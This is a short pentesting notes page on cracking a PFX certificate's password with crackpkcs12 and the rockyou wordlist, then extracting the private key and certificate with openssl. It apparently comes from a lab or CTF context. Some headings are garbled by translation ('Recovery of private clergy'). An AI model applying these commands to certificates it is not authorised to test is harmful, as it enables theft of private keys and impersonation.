---
description: >-
  Offensive security notes for Brute Force - PFX Certificate, with practical
  commands, exploitation workflow, validation steps, and pentesting context.
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Brute Force - PFX Certificate

<figure><img src="../../.gitbook/assets/image (1627).png" alt=""><figcaption></figcaption></figure>

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out priv-key.pem -nodes
```

<figure><img src="../../.gitbook/assets/image (1628).png" alt=""><figcaption></figcaption></figure>

#### To crack a pfx file by cracking the password, we will use the crackpkcs12 tool.

{% embed url="https://github.com/crackpkcs12/crackpkcs12" %}

```bash
crackpkcs12 -d /usr/share/wordlists/rockyou.txt legacyy_dev_auth.pfx
```

<figure><img src="../../.gitbook/assets/image (1630).png" alt=""><figcaption></figcaption></figure>

### **Obtaining the private license and certificate from the.PFX file**

Recovery of private clergy

<figure><img src="../../.gitbook/assets/image (1632).png" alt=""><figcaption></figcaption></figure>

Retrieving the certificate

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out certificate.pem
```

<figure><img src="../../.gitbook/assets/image (1633).png" alt=""><figcaption></figcaption></figure>
